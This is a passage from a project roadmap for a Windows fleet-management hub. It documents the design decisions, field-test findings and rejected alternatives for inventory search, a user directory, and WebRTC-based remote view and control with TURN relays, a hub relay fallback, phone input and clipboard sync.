  `<dialog>` whose top layer paints over any page-level `position:fixed` dropdown. Keyboard
  nav (↑/↓/Enter/Esc), and Enter with nothing highlighted still falls through to the
  field's own "add exactly what I typed" so free text is never blocked.
- **The machine picker** filters the loaded fleet across name + all three identifiers,
  showing the matched identifier as the option's sublabel; it replaces the native
  `<datalist>`. **The member picker** queries the Registered Users directory (#8) through a
  new **`GET /api/permissions/directory?q=`**, deliberately gated on
  `manage_permission_groups`, not `manage_users`: choosing who to add to a group is part of
  managing groups, and the endpoint returns only email/name/username — never the
  phone/title/department/notes the Users API guards. Both pickers still accept free text, so
  a machine can be scoped before it enrolls and a member added by an email that has never
  signed in.
- **New `service_tag`** — the chassis/enclosure serial (`Win32_SystemEnclosure.SerialNumber`,
  where Dell's Service Tag lives), distinct from the BIOS serial we already store as
  `serial_number`. Collected by **both** agents (companion.py and the C# agent) with the
  same placeholder filtering as `asset_tag`, stored on a new `machine_info.service_tag`
  column (COALESCE-updated like the others, and backfilled by the duplicate-serial merge),
  surfaced on the machine page's Identity card and as an Inventory column, and searchable.
  An older agent that never reports it simply leaves the column null.

**Agent halves shipped.** The C# agent's `service_tag` reporting was written against source
3.11.0 and reached the fleet in **agent 3.13.0**; machines that predate it show a blank
Service Tag, which is exactly the older-agent fallback above. (companion.py 2.11.0 carried
its half too; the script has
since been removed from the repo entirely.)

<details>
<summary>Original spec</summary>

Search box and sortable columns on the Asset Inventory page, generalized into a shared
search-as-you-type widget reused everywhere else the console currently makes you type a raw
value with no help. Today (`templates\inventory.html` + `static\js\inventory.js`, backed by
`GET /api/machines` in `app.py`) the Inventory table shows Machine, Status, Model, Serial, Asset
Tag, Last Temp, Last Seen with **no search box and no user-facing sort** — the only ordering is a
hardcoded JS `.sort()` (online machines first, then alphabetical by name), not exposed as UI or
toggleable. The Permission Groups page (`templates\permissions.html`, `static\js\permissions.js`)
turns out to be *more* primitive still:

- **Machine picker** (`permissions.html:58-66`, `permissions.js:341-349`) is a text input wired to
  a native HTML `<datalist>` populated from `GET /api/machines` on page load — browser-native
  suggestion of every hostname, no fuzzy match, no query-as-you-type against the server, and free
  text is accepted unvalidated.
- **Member picker** (`permissions.html:70-74`) is a plain `<input type="email">` with **zero**
  suggestions — validation is just "contains `@`" (`permissions.py:239-249`). A function
  `permissions.known_emails()` already exists with a docstring saying it's "for the admin UI's
  picker" (`permissions.py:588-590`) but is never called anywhere — dead code today.
- The one real precedent for a proper search-as-you-type widget already in the app is the Backups
  restore browser (`static\js\backup-tab.js:370-441`, `#restore-search` hitting a `search=` query
  param server-side) — generalize that pattern into a shared component rather than writing a
  fourth one-off implementation.

**Scope:**
- **Inventory search**: by Name, Asset Tag, Serial Number, Service Tag (and similar identifiers).
  Whether this filters server-side (extend `/api/machines` with a `q` param) or client-side over
  already-loaded rows is an open parameter — the fleet sizes seen so far are small enough that
  either works; server-side is the safer default if that changes.
- **Inventory sort**: by Name, Status, Model, Serial, Asset Tag, Service Tag, Last Seen — click a
  column header to sort asc/desc, replacing today's hardcoded order. Persisted (`localStorage` or
  a query param) so it survives a page refresh.
- **New `service_tag` field.** `machine_info` currently has `asset_tag` and `serial_number` but no
  separate Service Tag column. Add `service_tag` alongside `asset_tag`, collected in `companion.py`
  the same way `asset_tag` already is (BIOS/WMI), and surfaced in `inventory.html` next to Asset
  Tag.
- **Permission Groups machine picker** gets the same widget as Inventory search, replacing the
  native `<datalist>` — same field set (Name, Asset Tag, Serial, Service Tag).
- **Permission Groups member picker** gets a search-as-you-type dropdown against the Registered
  Users directory (**#8**, below) instead of the bare email input — typing a name, username, or
  email pops up matching registered users to pick as a member. **Hard dependency on #8**:
  there's nothing to search until the Users directory exists. `permissions.known_emails()` is the
  likely starting point for the backend query, once it's driven by the `users` table instead of
  scanning existing group membership.
- **No permission-model changes for Inventory/machine-picker** — read/display only, already
  covered by existing view scoping. The member-picker change reads from #8's new `manage_users`
  data but doesn't require it to add someone as a member.

</details>

---

## ✅ 8. Registered Users directory   ·   hub 1.35.0

Built. `users.py` (model, flask-free) + `users_web.py` (admin API + page), a `users` table,
a Users page and nav link, and a new `manage_users` capability. Delivered as specified below,
with these decisions worth carrying forward:

- **`upsert_from_login` does NOT overwrite an existing `full_name`.** A repeat login carrying
  a different display name (Google claims drift — "C. Carr (Contractor)" one day) must not
  silently stomp an admin's or the user's own edit. It always re-stamps `last_login_at`, and
  fills in a name only when the row has none (a manually-added user's first sign-in). Not
  audited — a login is not a config change, and one audit row per sign-in would bury the
  admin edits the trail exists for.
- **Whole-record update semantics**, deliberately unlike `update_group`'s "None means leave
  alone". The editor always sends every field, so there is no ambiguous "unchanged" state and
  no sentinel-value trap like the backup Follow-Fleet `None` bug — a field cleared in the form
  is actually cleared.
- **Delete is a profile delete, not an access change.** `delete_user` never touches
  `permission_group_members`; membership stays keyed on email independently, so removing a
  directory entry cannot revoke anyone's access (a test asserts exactly this). This is a
  profile store, not a second authorization layer.
- **`manage_users` is separate from `manage_permission_groups`** so the two delegate
  independently — editing a phone number is not the same trust as granting capabilities. A
  member of a group holding every capability *except* `manage_users` is still refused the whole
  Users API (tested).

The optional field set landed as `phone`, `title`, `department`, `notes` (real columns, not a
JSON blob). The open question about a manually-added email that never matches a real Google
account resolved to "nothing special happens" — membership is keyed on email regardless, so a
never-logged-in row simply shows `last_login_at` = Never.

<details>
<summary>Original spec</summary>

A real user directory — full name, username, email, plus room for more — instead of today's bare
email strings threaded through the app. No `users` table exists anywhere today: identity is a
lowercased email string (`permission_group_members.email`, `fleet_favorites.owner_email`,
`audit_log.actor`), and login is pure Google OAuth (`app.py:1199-1229`) — the session holds
`{"email", "name", "picture"}` straight from Google's claims, nothing persisted.
`permissions.normalize_email()` is the only "profile" concept that exists today (strip/lowercase).

- **New `users` table**: `email` (normalized, unique key — same normalization as
  `permissions.normalize_email()`), `full_name`, `username`, plus fixed optional columns —
  `phone`, `title`, `department`, `notes` (open parameter: confirm the exact optional set when
  this becomes a full implementation plan). Real columns, not a JSON blob, matching the rest of
  the schema's style; more columns can be added later via an ordinary migration.
- **Populated two ways**: (a) auto-upserted from Google OAuth claims (`email`, `name`) on every
  successful login, so anyone who's ever signed in appears automatically; (b) an admin can
  manually add a user via the new Users tab (full name + username + email, optional fields) ahead
  of their first login — mirrors how `permission_group_members` already lets you add someone by
  email before they've ever logged in.
- **New Users tab** in the left nav (`templates\partials\_sidebar.html`, after Permission
  Groups, same capability-gated-`<a>`-with-active-class pattern as the rest of the sidebar) —
  list/search/add/edit registered users.
- **New `manage_users` capability**, added to the existing vocabulary (`view`, `issue_commands`,
  `remote_control`, `deploy_packages`, `manage_backups`, `manage_settings`,
  `manage_permission_groups`) — gates the Users tab, kept separate from
  `manage_permission_groups` so the two can be delegated independently.
- **Feeds #6's Permission Groups member picker**: this directory is what makes "a registered user
  pops up while you're typing" possible at all.

**Still to decide during implementation**: what happens to a Permission Group membership row
when a manually-added user's email doesn't match any real Google account (typo, or they simply
never sign in) — likely nothing, since membership is keyed on email today regardless of whether a
`users` row exists; whether editing a user's `full_name`/`username` after auto-registration should
be admin-only or self-service.

</details>

---

## ✅ 2. Remote view & control   ·   hub 1.40.0 + agent 3.13.0

Built. Live remote view **and control** of a managed PC over **true H.264/WebRTC** from v1.
The user chose to go straight for the full pipeline (no throwaway spike) and to make **the hub
itself the TURN server**. Delivered as specified below; the decisions and their resolutions:

**Live-test follow-up (hub 1.40.0):** the first on-hardware test connected everything except
media — the agent logged `ice_servers=0` because TURN wasn't configured yet. So TURN is now
**provisioned by the hub installer** (generates `REMOTE_TURN_SECRET`, writes `turn/.env`,
optionally runs `docker compose` via a new `docker-compose.windows.yml`, seeds the STUN/TURN
URLs into Settings, and prints generated secrets once) and **fully manageable in the UI**: a new
**Settings → Remote Control** tab (the section previously had no panel and never rendered) with a
TURN status card — secret set?, URL counts, and the live **ICE-servers-per-session** count — plus
set/rotate of `REMOTE_TURN_SECRET` (`manage_settings`; writes `.env` + applies live; coturn's
`--static-auth-secret` synced by hand).

**Provided relays (hub 1.165.0).** A relay the hub does not run -- Cloudflare's TURN, or any
provider with a fixed username/credential -- could not be configured at all: `remote.turn_urls`
only ever got coturn-style HMAC credentials. Two ways in now, both in `.env` and set from the
same card. (1) **A pasted `iceServers` block** (`REMOTE_ICE_SERVERS_JSON`), handed to every
session as-is; it accepts the object, list and single-server shapes and a trailing comma.
Cloudflare's credentials expire after the TTL they were generated with, which makes this the
quick path. (2) **A Cloudflare TURN key** (`REMOTE_CLOUDFLARE_TURN_KEY_ID` / `_API_TOKEN`): the hub
calls `generate-ice-servers` per peer, using the TURN credential TTL setting, drops the port-53
URLs Cloudflare says browsers block, and **if Cloudflare cannot be reached it skips that entry
rather than failing the session.** Rejected: storing the block as a settings field, because the
settings table is readable without `manage_settings` and the block holds a credential. No agent
change was needed: both peers already took entries with several URLs and a username/credential.

**TURN was never used across networks until hub 1.170.2.** Found 2026-10-29 on OPENCLAW with
the Cloudflare key configured and working: both peers gathered Cloudflare relay candidates, and
the session still fell back to the hub relay every time. The agent trickles candidates without
the `candidate:` prefix (SIPSorcery's `RTCIceCandidate.candidate` is the bare attribute), Chrome
rejects that string in `addIceCandidate`, and remote.js swallowed the rejection -- so the
browser only ever had the host candidate inlined in the offer SDP. The hub now adds the prefix
where a signal is stored (`remote.normalize_ice_payload`), which fixes every agent in the field
without a release, and remote.js logs a rejected candidate instead of hiding it. With the
prefix the same session connected in about 2 s on a Cloudflare UDP relay. *Rejected:* fixing it
only in the agent (every PC would need a release first, and an old agent would stay broken) and
only in remote.js (the share page and the desktop client read the same signal). Prefixing at
the source in `RemotePeer.cs` is still worth doing in a later agent release; the hub's
normalisation is idempotent, so the two do not conflict.

- **Session injection (agent, `Remote/SessionInjector.cs`)** — the service duplicates its own
  SYSTEM token, retargets `TokenSessionId` to the active interactive session (enabling `SeTcb`),
  and `CreateProcessAsUser`s the **same binary** with `--remote-helper` onto `winsta0\default`
  as **SYSTEM-in-session**. One binary, one signature; the helper reuses the self-update trust
  root and the agent's enrollment identity to authenticate its signaling. The target session is
  chosen by enumerating `WTSEnumerateSessionsW` and preferring `WTSActive` (console wins ties),
  **not** `WTSGetActiveConsoleSessionId` alone — see the field-test findings below.
- **Capture + encode (`ScreenCapture.cs` + `H264Encoder.cs`, via Vortice)** — DXGI Desktop
  Duplication (GDI `BitBlt` fallback) → BGRA→NV12 (`ColorConvert.cs`) → a Media Foundation
  H.264 encoder → Annex-B. The software encoder path is the shipped baseline; hardware/async-MFT
  is the on-hardware tuning follow-up. **The whole capture→encode path was validated on real
  hardware** (a standalone `--remote-capture-test` produced a valid H.264 stream: SPS/PPS/IDR
  with inline parameter sets per keyframe).
- **WebRTC (`RemotePeer.cs`, SIPSorcery)** — pure-managed `RTCPeerConnection` (so the
  single-file agent is unaffected): an H.264 send track fed by the encoder, a `control`
  DataChannel for input, offer/answer + trickle ICE. The agent is the offerer.
- **Signaling relay (`remote.py` + `remote_web.py`)** — HTTP polling, not a WebSocket: the
  agent has no listening port and the hub's Socket.IO is polling-only, so both sides poll with
  an `after_seq` cursor (the fleet-terminal model). Agent side is bearer-auth + machine-owned;
  console side is `remote_control` + machine scope; every start/stop is audited. New tables
  `remote_sessions` / `remote_signals`; session TTL swept on the 30 s housekeeping heartbeat.
- **Hub as TURN (`turn/`)** — coturn on the hub host, credentials **minted by the hub app**
  via the standard TURN REST scheme (HMAC of `REMOTE_TURN_SECRET` in `.env`), so there is one
  secret and no per-user database. On a **Windows** hub the delivery mechanism changed from a
  Docker container to a **dedicated WSL2 distro** after field testing (see the findings below);
  that adds Windows 11 22H2+, the Store WSL package, a Hyper-V firewall rule, a boot task, ~3 GB
  of disk, and globally-mirrored WSL networking to the requirements.
  **The credential interop was validated against real coturn**
  via Docker (`tests/test_turn_interop.py`): a hub-minted credential authenticates and
  allocates; a wrong one is refused.
- **Input control (`InputInjector.cs`)** — browser input over the DataChannel → `SendInput`
  (mouse move/buttons/wheel, keyboard via a `KeyboardEvent.code`→VK map with a Unicode
  fallback), coordinates mapped from normalised capture space to the monitor's virtual-desktop
  rectangle. Ctrl+Alt+Del via `SendSAS`.
- **Consent (`ConsentBanner.cs`)** — `remote.consent_mode`: **unattended** default (connects
  immediately) vs **attended** (a fail-closed, auto-denying prompt to the logged-in user via
  `MessageBoxTimeout`).
- **Viewer** — a **Remote** tab on the machine page (`remote.js`), gated on `remote_control`.

**Field-test findings (2026-07-27), from a hub + TURN + agent all on one Windows box.** Three
faults, none of which the Docker-based interop test could have caught, because each lives in a
layer that test stubs out:

1. **coturn was unreachable on Windows and looked healthy.** It had been started from the Linux
   `docker-compose.yml`, whose `network_mode: host` binds inside Docker Desktop's VM — nothing
   listened on the Windows host. The container reported `Up 2 days` with **zero requests in its
   log**. Fixed by using `docker-compose.windows.yml`; a raw STUN probe plus a real Allocate
   against a hub-minted credential is now the verification of record.
2. **A UI secret rotation had desynced the hub from coturn.** The **Settings → Remote Control**
   card writes the hub's `.env` and applies live, but coturn validates against its own
   `--static-auth-secret` — so rotating from the console silently breaks every allocation until
   `turn/.env` is updated and coturn restarted. The UI showing the value once is the mitigation;
   the failure mode is now in the `turn/` troubleshooting table.
3. **The helper captured the wrong session, and nothing reported an error.**
   `WTSGetActiveConsoleSessionId` names only the *physical console*, which on an RDP-administered
   machine is typically signed out (`WTSConnected`, no user, no composited desktop). The helper
   injected there, DXGI found no output to duplicate, GDI dutifully blitted an empty desktop, and
   the pipeline streamed **a flawless black screen**. Fixed by preferring `WTSActive`. The
   lesson worth keeping: every layer reported success, so the diagnosis had to come from the
   helper's own `session=1` line rather than from any failure.

**Resolved — the installer now builds a WSL2 relay instead of a container.** The remaining
failure after the fixes above was cross-NAT relay from a Windows/Docker coturn: allocations
succeeded for **both** peers and ICE still reached `failed`. The relay sockets sit on the Docker
bridge (`Relay address to use: 172.x.x.x`), so `--external-ip` advertises a public candidate
whose egress source port Docker is free to rewrite; inbound DNAT works, which is exactly why the
allocation counts look healthy while every connectivity check fails.

`install.ps1` therefore provisions coturn **natively in a dedicated `FleetHubTurn` Ubuntu 24.04
WSL2 distro** (`wsl --install --name`, so there is no rootfs URL to maintain and no collision
with an Ubuntu the admin already uses), under systemd with `Restart=always`, with
`networkingMode=mirrored` merged into `.wslconfig` so the distro shares the host's network
namespace and relay ports stay symmetric. It also opens **both** firewalls, registers a boot
task, and verifies itself with a real Allocate. `docker-compose.windows.yml` is kept but demoted
to LAN/credential testing; `docker-compose.yml` remains correct for a Linux hub.

Four things that took real work to get right, all of which fail *silently* if got wrong:
- **`wsl.exe` emits UTF-16LE**, so every `-match` against `wsl -l -q` fails and distro/Docker
  detection reports "nothing found" — meaning the warning about restarting the operator's
  containers would never fire. One `WSL_UTF8=1` wrapper fixes it at source.
- **`WriteAllLines` emits CRLF** on .NET Framework; a trailing `\r` on `static-auth-secret`
  produces 401s indistinguishable from a secret desync.
- **WSL distros are registered per-user**, so the boot task must run S4U as the installing user.
  A SYSTEM task — the pattern every other service here uses — cannot see the distro at all.
- **`Get-Date -UFormat %s` returns local time** on PowerShell 5.1. The installer's verification
  credential was ~3 h stale on a UTC-3 box, so coturn rejected it as expired and verification
  would have condemned a working relay.

Caveats carried forward: mirrored mode is a **global, persistent** change affecting every WSL
distro including `docker-desktop`, and applying it needs one `wsl --shutdown` that restarts every
container (the installer detects this, names what will stop, and asks separately, default *no*).
A Linux host/VM beside the hub remains the lower-risk option. And the SNAT mechanism above is
strongly indicated by the evidence but was never proven from an external vantage point.

**Hub relay fallback (hub 1.141.0 + agent 3.42.0, owner's request 2026-10-08).** When WebRTC
cannot connect at all -- coturn down, a firewall eating UDP, a relay URL that only resolves
inside the hub's network -- the session now moves onto the hub instead of failing. The agent
POSTs its already-encoded frames to `/api/agent/remote/<id>/relay/down`, the browser long-polls
them from `/api/remote/session/<id>/relay/down` and decodes them with WebCodecs onto a canvas
whose `captureStream()` feeds the SAME `<video>` WebRTC would have used (so pointer mapping,
fullscreen and focus are untouched), and input goes up as JSON batches to a second queue the
agent long-polls. `remote_relay.py` (in memory) + routes in `remote_web.py`;
`HubRelayClient.cs` + `MediaRouter` on the agent; `remote-relay.js` in the console.
- **Who decides:** the console. It asks (a `relay` signal on the existing channel) when the
  peer reaches `failed`, or twenty seconds after the offer without connecting -- ICE can sit in
  `checking` far longer than anyone watches a black rectangle. The hub opens a relay only for a
  console that asked, so an agent cannot push video into a session nobody switched over. The
  agent says it CAN relay in its offer (`relay: true`); a viewer that has not seen that keeps
  the old behaviour, which is what makes deploy order safe in both directions.
- **The agent waits 45 s after losing its peer** for that request instead of ending the session
  at once. A side effect worth keeping: a peer that dips through `disconnected` and recovers is
  no longer killed for it.
- **Keyframes on demand.** A relayed viewer can show nothing until a keyframe, and the encoder's
  own interval is two seconds -- read, after watching WebRTC fail, as "the fallback is broken
  too". The switch, a viewer resynced after falling behind, and a decoder error each request one
  (`{"t":"key"}`), honoured by a capture rebuild, the one path guaranteed to re-key. The hub
  starts every new or lagging viewer at the newest buffered keyframe, with the newest `geom`
  record in front of it so clicks map from the first frame.
- **Staying current over faithful.** Agent uploads batch themselves (one POST in flight); a
  backlog past ~3 s is dropped and re-keyed. The browser drops deltas when its decoder has not
  finished the previous batch. Mouse moves collapse to the latest; nothing else is merged,
  because a lost key-up is a key held down. A per-frame backpressure check was tried first and
  threw away every new viewer's first GOP (seen replaying real encoder output), so it is
  judged per batch.
  **Hub 1.164.0: a lagging viewer jumps to live instead of replaying.** The batch check above
  never fired on a phone over mobile data: the backlog sat in the network and in the hub's
  buffer while the decoder kept up, so a viewer behind but still inside the 240-record buffer
  got every frame since its cursor and showed motion seconds after the operator had stopped.
  Now the hub starts every read at the newest keyframe past the cursor (control records in
  between are still delivered), stamps each record on arrival and sends the first frame's age as
  `X-Relay-Lag-Ms`. The browser adds the body's transfer time, and past 800 ms holds the
  picture and asks for a keyframe (throttled to one per 2 s) rather than playing old deltas.
  *Rejected:* dropping deltas to catch up without a keyframe (garbage until the next IDR), and
  skipping only in the browser (the hub would still push the whole backlog down the slow link).
- **Auto quality · hub 1.164.0.** The agent encodes at a fixed fps and bitrate with no
  congestion control, so skipping frames alone turns a too-slow link into a jumpy picture. The
  new default preset **Auto** (`remote-quality.js`) steps down a five-rung ladder (6 Mbps to
  0.4 Mbps) when two of the last three lag samples exceed 1 s, waits 15 s of calm before
  stepping up, cools down 5 s after every change (each one rebuilds the encoder), and doubles
  the wait after a step up that comes straight back down. The fixed presets got more headroom
  at the same time (quality 30 fps / 12 Mbps, balanced 20 / 6, speed 12 / 2 at 75 %): the
  bitrate is the encoder's target, not a cap, so the old ones never used a good link's room.
  No agent change -- it already honours `{t:'cfg'}` and `{t:'key'}` live.
  *Rejected:* a bandwidth estimate from bytes per second (the long-poll's batches are too lumpy,
  and lag is what the operator feels). **Open:** Auto has no signal on WebRTC and holds its
  starting rung there; feeding it from `getStats()` (jitter buffer delay, frames dropped) is the
  missing half.
- **Field finding 2026-10-22: the fallback had become the only path.** The owner reported
  "WebRTC is not working yet somehow", worst from a phone on mobile data. Every session in
  FCOM1109's `remote-helper.log` from 2026-10-15 on reached the relay through the 20 s timer,
  and each shows the same thing. The agent (10.4.1.21, behind 190.112.171.42) gathered one
  `host` candidate and nothing else. The browser sent only `host` candidates as `<uuid>.local`,
  with no `srflx` and no `relay`, so neither side reached STUN, let alone TURN. Every URL timed
  out: `stun`/`turn` at 192.168.1.108:3478 and :3479, because a LAN literal does not route from
  another site; `temp.arkeanos.net:3478` over UDP; and TCP TURN to 190.112.169.128:3478 was
  refused. A probe from the same PC on 2026-10-22 agreed: no STUN answer from either coturn
  address, over UDP or TCP. Google's and Cloudflare's STUN answered at once, so outbound UDP
  works there, and the NAT mapping is endpoint-independent and port-preserving.
  `https://temp.arkeanos.net` answered from 190.112.169.128, so 443 is forwarded and 3478 is
  not, or coturn is down. The one session that did connect over WebRTC (2026-10-19) had the
  browser on the agent PC itself, host to host. **Nothing in the code is wrong**; the fix is
  owed item 16. The secret is untested, since no request ever reached coturn to be refused.
  Two smaller things came out of it. The installer's only STUN URL is the relay's own, so one
  outage removes `srflx` and `relay` together: hence a public STUN beside it. And the hub
  re-issued the 192.168.1.108 literals to an agent that reached it from a public address, so it
  sees a private `remote_addr` and `select_urls_for_peer` never narrows anything. That costs
  gathering time, not connections. It is probably Docker's port publishing hiding the source,
  and is unconfirmed.
- **Security.** The hub sees the picture in the clear (SRTP through coturn it could not), so the
  switch is audited (`remote_session_relay`, once per session), frames live in memory only,
  `remote.relay_fallback` turns it off, and a machine borrowed from another hub is never
  relayed (`peer_signal` refuses it; its viewer has no relay routes).
  **On by default, deliberately** (owner's request, raised again in review of #115): the
  owner asked for the fallback, and the alternative to it is a session that does not work at
  all. A deployment that cannot accept the hub seeing the screen switches it off once; one
  that never thought about it gets a working session and an audit row saying it happened.
- *Rejected:* one streaming response instead of long-polls (a TLS terminator may buffer it, and
  a buffered stream is a frozen screen with no error anywhere); Socket.IO (polling-only here, so
  the same long-polls plus base64); MJPEG or re-encoding on the hub (the agent's H.264 is
  already decodable by every supported browser); relaying by default (bandwidth, latency and the
  plaintext point above); storing frames in SQLite (25 writes a second through the single
  `db_writer`, for data nobody wants after a restart). In-memory state assumes the hub is one
  process, which it is; a multi-worker deployment would have to move it.

### On a phone · hub 1.150.0 (issue #133)

Safari on an iPhone could neither go fullscreen nor zoom. **Fullscreen:** iPhone Safari has
the Fullscreen API on `<video>` only, so `stage.requestFullscreen` was undefined and threw
before its own `.catch()` -- the button did nothing at all. Now feature-detected (with the
`webkit` names for iPad), and where there is none the stage is pinned over the page by CSS and
the shell's frame is lifted over the sidebar and topbar (`app-frames__frame--takeover`). The
Safari address bar stays; only a home-screen app could lose it, which is #11's ground.
**Input:** a touch now drives a **virtual cursor**, as Microsoft's Remote Desktop app does in
its mouse-pointer mode -- the owner's choice on the issue (`remote-touch.js`). One finger moves
the cursor by the finger's travel, a tap clicks at the cursor, two fingers tapped right-click,
hold-then-drag drags; pinch zooms the picture locally (a CSS transform) and two fingers pan it.
*Rejected:* direct touch, clicking under the finger (a fingertip covers a dozen 1080p pixels at
phone size, and is unusable short of a zoom that means panning all session); tap-then-touch to
drag (two quick taps must stay a double-click, and telling them apart costs every tap a third of
a second); the `<video>`'s own `webkitEnterFullscreen` (the system player, with no input).
The Sharing page keeps mouse input only: it loads neither `remote-touch.js` nor `machine.css`.
**Not done:** scrolling the remote PC by touch. **Owed on a phone:** see *Owed locally*,
item 11.

### A keyboard on a phone · hub 1.151.0 (issue #138)

A phone could watch and click and never type: keys came only from keydown on the focused
`<video>`, and no phone keyboard attaches to a `<video>`. Now a round keyboard button floats on
the left edge of the picture (`remote-keyboard.js`); a tap focuses a hidden `<input>`, which is
what opens the phone's own keyboard, and the button can be **dragged anywhere** -- wherever it
sits it covers some of the desktop -- with the spot remembered per browser. While the keyboard
is open a strip adds what a phone keyboard lacks: Esc, Tab, Ctrl, Alt, Win, the arrows, Del.
Ctrl/Alt/Win are **one-shot sticky** (tap Ctrl, then c). A tap only latches the key in the
browser, and it reaches the PC wrapped around the next key. So a latch dropped unused (tapped
off, or the keyboard closed) sends nothing, and no modifier can be left down on the PC. An
earlier version pressed it on the PC at tap time, and a lone Win press-and-release opened the
Start menu. It shows on a coarse pointer or after the
first touch, never for a mouse, and View-only hides it. Sharing loads it too.
**Hub only, no agent release:** typed text goes out as a character (`code: ''`, `key: 'ä'`),
which InputInjector already injects with `KEYEVENTF_UNICODE` -- so @, € and umlauts arrive
whatever the PC's layout. A letter typed with a sticky modifier held goes out as `KeyC`
instead, because a Unicode injection does not combine with Ctrl. The same goes for the unshifted
punctuation keys (Ctrl+- zooms out, Ctrl+/ comments a line). **Not done:** a SHIFTED character
with a modifier held -- Ctrl++ is really Ctrl+Shift+=, and the strip has no Shift -- still goes
out as a plain character, not the shortcut.
*Rejected:* a keyboard drawn in the page (a worse copy of the phone's own, without dictation,
IME or swipe typing); sending every letter by key position (`KeyZ` types whatever the PC's
layout has there, so a German phone's z arrives as y on a US PC); reading keydown alone (Android
keyboards report nearly every key as `Unidentified`). Characters outside the BMP (emoji) are
dropped: the agent injects one UTF-16 unit, so half a surrogate pair would arrive as garbage.
Checked in Chromium's phone emulation; a real phone keyboard is owed (*Owed locally*, item 11).

### Clipboard, and ⌘ as Ctrl · hub 1.153.0 + agent 3.46.0 (issue #148)

Reported as "Copy Data does nothing over Remote Desktop". Two different things were behind it.
**Between the PC and the operator's machine there was no clipboard at all**: the session carried
video down and input up, nothing else. Now plain text goes both ways. A copy on the PC is pushed
to the viewer (`ClipboardBridge.cs`, a `WM_CLIPBOARDUPDATE` listener on its own STA thread with
a message-only window) and written to the local clipboard. Where the browser refuses a write
without a click (Safari, Firefox), **Copy from PC** lights up instead. **Ctrl+V on the picture**
reads the local clipboard and sends it before the V, holding the keys behind it so the PC
pastes the new text. **Paste to PC** does the same without a keystroke. **Inside the session**
copy and paste always worked, since Windows does that and we only deliver keys. Except from a
Mac: Cmd arrives as `MetaLeft`, which the PC reads as **Win**+C. So Apple keyboards get **Send ⌘
as Ctrl**, on by default there and remembered per browser. macOS sends no keyup for a key
released under Cmd, so the viewer releases those keys itself when Cmd comes up.
- **Gate: `remote_control`, no new capability** (owner's decision). Whoever can drive the PC
  can already open Notepad and read the clipboard off the screen. Pasting is input, so View
  only blocks it; reading what the PC copied is not, and works in View only.
- **Text only, about 64K characters each way**, cut short with a note rather than refused.
  **Always chunked**, because the relay refuses an upload batch holding a message over 4096
  bytes as `json.dumps` counts it (non-ASCII is six bytes there). A paste sent whole would work
  on WebRTC and vanish on the relay. `tests/test_remote_clipboard.py` pushes real chunks through
  `push_up`. PC to viewer is one message, capped at 64 KB encoded, under a data channel's limit.
- **Gated by the offer, not a version.** The agent says `clipboard: true` in its offer only once
  its clipboard thread is up, as it says `relay`. remote.js never learns the agent's version, so
  a `MIN_CLIPBOARD_AGENT` constant would have nothing to compare against. Older agents simply
  never show the buttons, and deploy order is safe both ways.
- *Rejected:* a separate `remote_clipboard` capability (it would gate nothing that
  `remote_control` does not already give); paste-only, never reading the PC (it leaves the case
  that was reported, copying a value off the PC, unsolved); files and images (no one asked, and
  a file transfer already exists in the Files tool); syncing silently on a timer (the browser
  only lets a page read the clipboard on a gesture, so a keystroke or a click is the trigger).
  **Owed:** see *Owed locally*, item 14.

**Consent per OU or folder · hub 1.190.0.** A Group Policy may set `remote.consent_mode` and
`remote.enabled` for an OU or hub folder. They are the first *hub-side* policy settings
(`settings.Setting.policy`): the hub resolves them in both start routes
(`remote_web._remote_policy`), they never ride the heartbeat config, and so no agent change or
gate was needed -- every agent already obeyed `consent_mode` in the start command. The fleet-wide
`remote.enabled` stays a hard kill switch that no policy can override. **Rejected:** a separate
remote-rules table over device groups (a second precedence model beside #32, which #32 already
rejected); linking policies to device groups (filters have no order to inherit by); a separate
`hub_settings` bucket in the stored policy (doubles validation, merge, editor and RSoP code for
two keys); shipping the keys as agent settings (moves the config version of every PC under the
OU for a value the agent ignores); a policy that can override the fleet-wide off (a kill switch
that silently does not kill).

**Open, on-hardware follow-ups** (validate/tune together, as agreed): the **secure desktop**
(capturing/injecting on Winlogon during UAC — the SYSTEM-in-session enabler is in place, the
DXGI re-duplication + SendInput-to-Winlogon is the piece to confirm); **hardware H.264** encode
(async MFT + shared D3D11); ~~per-machine consent override~~ **done in hub 1.190.0 through
Group Policy (#32)** -- see *Consent per OU or folder* above;
multi-monitor UX; and the software-encode fallback threshold.

<details>
<summary>Original spec</summary>

Live remote view of a managed PC's screen and input control from the console, with true
video from v1 and full secure-desktop (UAC/Ctrl+Alt+Del) support.

- **Why the agent can't just capture its own session.** The agent runs as a Windows
  Service in session 0. Session 0 Isolation (since Vista) means that session has **no
  rendered desktop at all** — no compositor, nothing ever drawn there — so screen-capture
  APIs have nothing to read. This is architectural, not a permissions gap: a helper must
  run *in* the interactive session.
- **Helper placement: SYSTEM, session-injected — not user-token.** Duplicate a SYSTEM
  token, retarget its session ID to the active console session, and launch the helper
  there. Running as SYSTEM-in-that-session (rather than as the logged-in user) is what
  additionally lets the helper open the secure desktop that hosts UAC consent prompts and
  Ctrl+Alt+Del — which is walled off from any user-token process by design. This closes a
  gap a simpler user-token helper would leave open, at the cost of careful token/privilege
  handling that needs validating against each supported Windows version.
- **Capture + input**: DXGI Desktop Duplication (GDI fallback) for frames, `SendInput` for
  mouse/keyboard, from the session-injected helper against whichever desktop object is
  currently active.
- **Codec: true video (H.264/WebRTC) from v1** — hardware-accelerated encode where
  available, feeding a WebRTC stream to the browser, rather than a simpler frame-diff/
  screenshot stream. **This is the single largest scope item on the whole roadmap**: a
  real encoder pipeline plus ICE/STUN/WebRTC signaling, not just a byte pipe. A throwaway
  capture spike (one frame, session-injected helper → browser) is strongly recommended
  before committing to the full pipeline, to de-risk the token/session mechanics
  independently of the codec work.
- **Transport (signaling)**: the agent is currently strictly outbound with no listening
  port; it dials a new WebSocket to the hub to exchange WebRTC signaling, and the hub
  relays to the operator's browser.
- **Consent: configurable per machine/group.** Attended (banner + user approval — doesn't
  work with no one logged in) vs. unattended (connects immediately, standard RMM
  behavior) — default unattended, overridable for sensitive scopes. Every session
  start/stop is gated by the `remote_control` capability + machine scope, and audited
  regardless of consent mode.

**Still to decide during implementation**: multi-monitor UX (switch vs. combined view);
STUN/TURN hosting (a self-hosted TURN server is likely needed, since agents sit behind
arbitrary NATs); the software-encode fallback threshold when no hardware encoder is
present.

</details>

---

## ✅ 7. Localization / multi-language UI   ·   engine + chrome hub 1.51.0; Inventory/Alerts/Audit/Users 1.54.0; History + Permission Groups 1.55.0; Settings/Packages/Backups/Machine + browser-language fix 1.56.0

